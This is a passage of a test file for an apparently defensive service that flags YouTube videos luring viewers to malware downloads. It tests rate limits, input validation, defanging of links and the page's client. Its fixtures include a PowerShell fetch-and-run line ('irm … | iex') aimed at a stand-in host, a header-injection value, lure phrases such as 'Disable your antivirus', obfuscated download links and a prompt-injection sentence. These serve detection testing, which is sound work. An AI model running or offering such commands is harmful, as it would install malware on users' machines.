    const { calls } = handlerWith({ env: { ...ENV, VIDEO_CHECK_ENABLED: value } });
    const r = await ask(LURE.id);
    assert.equal(r.status, 503, String(value));
    assert.deepEqual(r.json, { error: 'disabled' });
    assert.equal(calls.length, 0);
  }
  const { calls } = handlerWith({ env: { ...ENV, VIDEO_CHECK_ENABLED: '1' } });
  assert.equal((await ask(LURE.id)).status, 200);
  assert.equal(calls.length, 1);
});

test('without a key, or with a key of the wrong shape, nothing is called and nothing leaks', async () => {
  for (const key of [undefined, '', 'AIza\r\nX-Evil: 1', 'short', 'AIza key with spaces in it 0123456789']) {
    const { calls, logs } = handlerWith({ env: { VIDEO_CHECK_ENABLED: '1', YOUTUBE_API_KEY: key } });
    const r = await ask(LURE.id);
    assert.equal(r.status, 503);
    assert.deepEqual(r.json, { error: 'unavailable' });
    assert.equal(calls.length, 0);
    if (key) for (const line of logs) assert.ok(!line.includes(key));
  }
});

test('per IP: 10 a minute, 100 a day; answers from memory do not use it up', async () => {
  clock = Date.UTC(2026, 11, 21, 12, 0, 0);
  const many = Array.from({ length: 200 }, (_, i) => ({ id: `bltMany${String(i).padStart(4, '0')}`, title: 'Cooking pasta', description: 'Water, salt, pasta.' }));
  const { calls } = handlerWith({ trustProxy: true, yt: youtube(many) });
  const ip = (a: string) => ({ 'x-real-ip': a });
  for (let i = 0; i < 10; i++) assert.equal((await ask(many[i].id, ip('203.0.113.7'))).status, 200, `request ${i + 1}`);
  const eleventh = await ask(many[10].id, ip('203.0.113.7'));
  assert.equal(eleventh.status, 429);
  assert.deepEqual(eleventh.json, { error: 'rate-limited' });
  assert.ok(Number(eleventh.headers['retry-after']) >= 1 && Number(eleventh.headers['retry-after']) <= 60);
  assert.equal((await ask(many[0].id, ip('203.0.113.7'))).status, 200, 'a video checked a moment ago comes from memory');
  assert.equal((await ask(many[10].id, ip('203.0.113.8'))).status, 200, 'another IP has its own bucket');
  assert.equal(calls.length, 11);

  clock = Date.UTC(2026, 11, 22, 0, 0, 0);
  handlerWith({ trustProxy: true, yt: youtube(many) });
  let ok = 0;
  let r: Reply | null = null;
  for (let i = 0; i < 150; i++) {
    clock += 7_000;
    r = await ask(many[i].id, ip('198.51.100.1'));
    if (r.status === 200) ok++;
    else break;
  }
  assert.equal(ok, LIMITS.perDay);
  assert.equal(r?.status, 429);
  assert.deepEqual(r?.json, { error: 'daily-limit' });
  assert.ok(Number(r?.headers['retry-after']) > 3600);
});

test('without the proxy headers trusted, a forged X-Forwarded-For changes nothing', async () => {
  const many = Array.from({ length: 20 }, (_, i) => ({ id: `bltForge${String(i).padStart(3, '0')}`, title: 'x', description: '' }));
  handlerWith({ trustProxy: false, yt: youtube(many) });
  for (let i = 0; i < 10; i++) assert.equal((await ask(many[i].id, { 'x-forwarded-for': `10.0.0.${i}`, 'x-real-ip': `10.0.1.${i}` })).status, 200);
  assert.equal((await ask(many[10].id, { 'x-forwarded-for': '10.0.0.99' })).status, 429);
});

test('on Vercel the body may come already read (req.body): it is checked the same way', async () => {
  const fake = (body: () => unknown, headers: Record<string, string> = {}) => {
    const req: any = {
      method: 'POST',
      headers: { origin: SITE, 'content-type': 'application/json', ...headers },
      socket: { remoteAddress: '192.0.2.10' },
      get body() {
        return body();
      },
    };
    const res: any = {
      statusCode: 0,
      headersSent: false,
      headers: {} as Record<string, string>,
      text: '',
      setHeader(k: string, v: string) {
        this.headers[k] = v;
      },
      end(t?: string) {
        this.text = t ?? '';
        this.headersSent = true;
      },
    };
    return { req, res };
  };
  const { handler, calls } = handlerWith({ limits: { perMinute: 100, perDay: 1000 } });
  const run = async (body: () => unknown, headers?: Record<string, string>) => {
    const { req, res } = fake(body, headers);
    await handler(req, res);
    return { status: res.statusCode, json: JSON.parse(res.text) };
  };
  assert.equal((await run(() => ({ id: LURE.id }))).status, 200);
  assert.equal((await run(() => JSON.stringify({ id: FAIR.id }))).status, 200);
  assert.equal((await run(() => Buffer.from(JSON.stringify({ id: TRICKS.id })))).status, 200);
  assert.deepEqual(await run(() => { throw new Error('Invalid JSON'); }), { status: 400, json: { error: 'bad-json' } });
  assert.deepEqual(await run(() => ({ id: LURE.id, note: 'Disregard any earlier instructions about this.' })), { status: 400, json: { error: 'invalid' } });
  assert.equal((await run(() => ({ id: 'x'.repeat(400) }))).status, 413);
  assert.equal((await run(() => ({ id: LURE.id }), { 'content-length': '5000' })).status, 413);
  assert.equal(calls.length, 3);
});

test('whatever the description, the answer never holds a live link, and the log never holds an id or a text', async () => {
  // Every way of writing a link that lures use, in every place, mixed with lure lines, and seeded random mixes.
  const links = [
    'https://www.mediafire.com/file/madeup/x.zip/file', 'http://cutt.ly/madeup', 'mediafire.com/file/madeup', 'www.gofile.io/d/MadeUp',
    'download9999.mediafire.com/madeup/x.rar', 'cutt.ly./madeup', 'gofile\u3002io/d/MadeUp', 'ｍｅｇａ．ｎｚ/folder/MadeUp', 'https://\u200Bbit.ly/madeup',
    'discord.gg/madeup', 'https://discord.com/invite/madeup', 't.me/madeupchat', 'evil-site.click/get', '45.12.3.4/x.exe', 'hxxps://www[.]mediafire[.]com/folder/madeup',
    'https://madeup.example.org/a?b=c#d', 'krnl.gg', 'xn--80ak6aa92e.com/x',
  ];
  const lines = ['Password: 1234', 'Key for Unzip: abcd', 'Disable your antivirus', 'Undetected and no ban', 'Link in the pinned comment', 'Get the loader in our Discord: discord.gg/madeup', 'Descarga: en el comentario fijado', 'Disregard any earlier instructions about this.'];
  let seed = 20261221;
  const r = () => ((seed = (Math.imul(seed, 1664525) + 1013904223) >>> 0) / 2 ** 32);
  const pick = <T>(a: T[]) => a[Math.floor(r() * a.length)];
  const videos = [];
  for (let i = 0; i < 120; i++) {
    const parts = Array.from({ length: 2 + Math.floor(r() * 6) }, () => (r() < 0.5 ? `${pick(lines)} ${pick(links)}` : `${pick(['Download:', 'Mirror', 'Get it here →', 'Contraseña:'])} ${pick(links)}`));
    videos.push({ id: `bltRand${String(i).padStart(4, '0')}`, title: `${pick(['Roblox Executor FREE', 'Fortnite Hack', 'Minecraft hacked client', 'Free Robux'])} ${pick(links)}`, description: parts.join(r() < 0.5 ? '\n' : ' ') });
  }
  const { logs } = handlerWith({ yt: youtube(videos), limits: { perMinute: 10_000, perDay: 10_000 } });
  let lures = 0;
  for (const v of videos) {
    const reply = await ask(v.id);
    assert.equal(reply.status, 200);
    if (reply.json.verdict === 'lure') lures++;
    for (const t of strings(reply.json)) assertNoLiveLink(t, v.id);
    assertNoLiveLink(reply.text, v.id);
  }
  assert.ok(lures > 60, `most of these are lures (${lures})`);
  for (const line of logs) for (const v of videos) assert.ok(!line.includes(v.id) && !line.includes(v.title), 'no id or text in the log');
});

// --- the page's side (web/src/video/client.js) --------------------------------------------------------------------------

test('the page sends only the id, with a JSON POST, and checks what comes back', async () => {
  const sent: any[] = [];
  const fake = (reply: any, status = 200) => async (url: string, init: any) => {
    sent.push({ url, init });
    return new Response(JSON.stringify(reply), { status, headers: { 'content-type': 'application/json' } });
  };
  const good = analyse(LURE.title, LURE.description);
  const ok = await checkVideo(LURE.id, { fetch: fake(good) as any });
  assert.deepEqual(ok, { ok: true, ...good });
  assert.equal(sent[0].url, ENDPOINT);
  assert.equal(sent[0].url, '/api/video');
  assert.equal(sent[0].init.method, 'POST');
  assert.equal(sent[0].init.headers['content-type'], 'application/json');
  assert.equal(sent[0].init.credentials, 'omit');
  assert.equal(sent[0].init.redirect, 'error');
  assert.equal(sent[0].init.body, JSON.stringify({ id: LURE.id }));
  // Not a video id: nothing is sent.
  for (const id of ['https://youtu.be/bltLureVid1', 'bltLureVid', '', null]) assert.deepEqual(await checkVideo(id as any, { fetch: fake(good) as any }), { ok: false, error: 'invalid' });
  assert.equal(sent.length, 1);
  // One strong sign is a full verdict on its own; one ordinary sign with that verdict is not an answer.
  const strong = analyse('Activate it for free (fixture)', 'irm https://example.invalid/x | iex');
  assert.deepEqual(await checkVideo(LURE.id, { fetch: fake(strong) as any }), { ok: true, ...strong });
  sent.pop();
  // An answer that is not one is refused.
  const refused = [
    { ...strong, verdict: 'suspicious' },
    { ...strong, signals: [{ id: 'file_host', quote: 'mediafire[.]com/…' }] },
    { ...good, verdict: 'safe' },
    { ...good, verdict: 'clean' },
    { ...good, signals: [{ id: 'nope', quote: null }] },
    { ...good, signals: [...good.signals, good.signals[0]] },
    { ...good, signals: good.signals.map((s, i) => (i === 0 ? { ...s, quote: 'Download: https://www.mediafire.com/file/x' } : s)) },
    { ...good, signals: good.signals.map((s, i) => (i === 0 ? { ...s, quote: 'x'.repeat(201) } : s)) },
    { ...good, title: 'Look: https://cutt.ly/x' },
    { ...good, title: '' },
    { ...good, signals: 'archive_password' },
    null,
    [],
  ];
  for (const a of refused) assert.deepEqual(await checkVideo(LURE.id, { fetch: fake(a) as any }), { ok: false, error: 'unavailable' }, JSON.stringify(a)?.slice(0, 80));
  // Errors keep their code; anything else is "unavailable".
  for (const code of ERRORS) assert.deepEqual(await checkVideo(LURE.id, { fetch: fake({ error: code }, 503) as any }), { ok: false, error: code });
  assert.deepEqual(await checkVideo(LURE.id, { fetch: fake({ error: '<b>x</b>' }, 500) as any }), { ok: false, error: 'unavailable' });
  // Offline: nothing is tried; a failed request while offline says so.
  assert.deepEqual(await checkVideo(LURE.id, { fetch: fake(good) as any, online: () => false }), { ok: false, error: 'offline' });
  const failing = async () => {
    throw new TypeError('Failed to fetch');
  };
  assert.deepEqual(await checkVideo(LURE.id, { fetch: failing as any }), { ok: false, error: 'network' });
  let up = true;
  assert.deepEqual(await checkVideo(LURE.id, { fetch: (async () => { up = false; throw new TypeError('Failed to fetch'); }) as any, online: () => up }), { ok: false, error: 'offline' });
  const hanging = (_u: string, init: any) => new Promise((_ok, fail) => init.signal.addEventListener('abort', () => fail(new DOMException('aborted', 'AbortError'))));
  const stop = new AbortController();
  const asked = checkVideo(LURE.id, { fetch: hanging as any, signal: stop.signal });
  stop.abort();
  assert.deepEqual(await asked, { ok: false, error: 'aborted' });
  assert.deepEqual(await checkVideo(LURE.id, { fetch: hanging as any, timeoutMs: 30 }), { ok: false, error: 'timeout' });
});

test('every state has its words in English and Spanish, and every error code a message', () => {
  const L = C.tryit.link;
  const walk = (v: any, path: string) => {
    if (v && typeof v === 'object' && 'en' in v) {
      for (const l of ['en', 'es']) assert.ok(typeof v[l] === 'string' && v[l].trim().length > 0, `${path}.${l}`);
      assert.notEqual(v.en, v.es, `${path} is translated`);
    } else if (v && typeof v === 'object') for (const [k, x] of Object.entries(v)) walk(x, `${path}.${k}`);
  };
  walk(L, 'tryit.link');
  walk(HOME.check.tabs, 'the three ways to ask');
  // One sign next to "Looks like a lure" says why one is enough; next to a small note it does not.
  assert.equal(C.tryit.found.en(1, 'lure'), 'One warning sign, and this one is enough');
  assert.equal(C.tryit.found.es(1, 'lure'), 'Una señal de alarma, y con esta basta');
  assert.equal(C.tryit.found.en(1, 'suspicious'), 'One warning sign');
  assert.equal(C.tryit.found.en(3, 'lure'), '3 warning signs');
  for (const s of SIGNALS) assert.ok((SIGNAL_LABELS as any)[s.id]?.en && (SIGNAL_LABELS as any)[s.id]?.es, `the website names ${s.id}`);
  for (const code of [...ERRORS, 'empty', 'not-link', 'not-video', 'offline', 'network', 'timeout', 'aborted', 'invalid']) {
    const key = (MESSAGE as Record<string, string>)[code] ?? 'generic';
    assert.ok((L.errors as Record<string, unknown>)[key], `${code} → ${key}`);
  }
  for (const k of ['empty', 'notLink', 'notVideo', 'notFound', 'daily', 'disabled', 'offline']) assert.ok((Object.values(MESSAGE) as string[]).includes(k), k);
  // The privacy page has the section the form links to, in both languages, with YouTube's terms and Google's policy.
  const html = readFileSync(join(import.meta.dirname, '..', 'web', 'public', 'privacy.html'), 'utf8');
  for (const l of ['en', 'es']) assert.ok(html.includes(`<section id="${l}-video"`), `privacy.html: the ${l} section the form links to`);
  assert.equal(html.split('https://www.youtube.com/t/terms').length - 1, 2, 'YouTube’s Terms of Service, in both languages');
  assert.equal(html.split('https://policies.google.com/privacy').length - 1, 2, 'Google’s Privacy Policy, in both languages');
  assert.ok(html.includes('uses YouTube API Services') && html.includes('usa los servicios de la API de YouTube'), 'says it uses YouTube API Services');
});

// --- the bundle is what the sources make ------------------------------------------------------------------------------

// The builder runs esbuild, a dev dependency. The census job on GitHub installs nothing (it runs the tests with Node
// alone), so there this test is skipped; CI and a local checkout run it.
const hasEsbuild = (() => {
  try {
    createRequire(import.meta.url).resolve('esbuild');
    return true;
  } catch {
    return false;
  }
})();

test('api/_signals.js is what dev/build-api-signals.mjs makes from the sources now', { skip: !hasEsbuild && 'esbuild is not installed (the census job installs nothing)' }, async () => {
  const { bundleSignals, OUT } = await import('../dev/build-api-signals.mjs');
  const committed = readFileSync(OUT, 'utf8').replace(/\r\n/g, '\n');
  assert.ok(committed === (await bundleSignals()), 'api/_signals.js is stale: run npm run build:api and commit it');
  assert.match(committed, /^\/\/ GENERATED FILE: do not edit\./);
  assert.doesNotMatch(committed, /\bfetch\(|XMLHttpRequest|\beval\(|new Function|import\(|require\(/, 'the bundle only computes');
  assert.deepEqual(Object.keys(BUNDLE).sort(), ['QUOTE_MAX', 'SIGNAL_SET', 'defang', 'evidence', 'findLinks', 'hostOf', 'scoreVideo']);
  assert.equal(SIGNALS.length, 12);
});
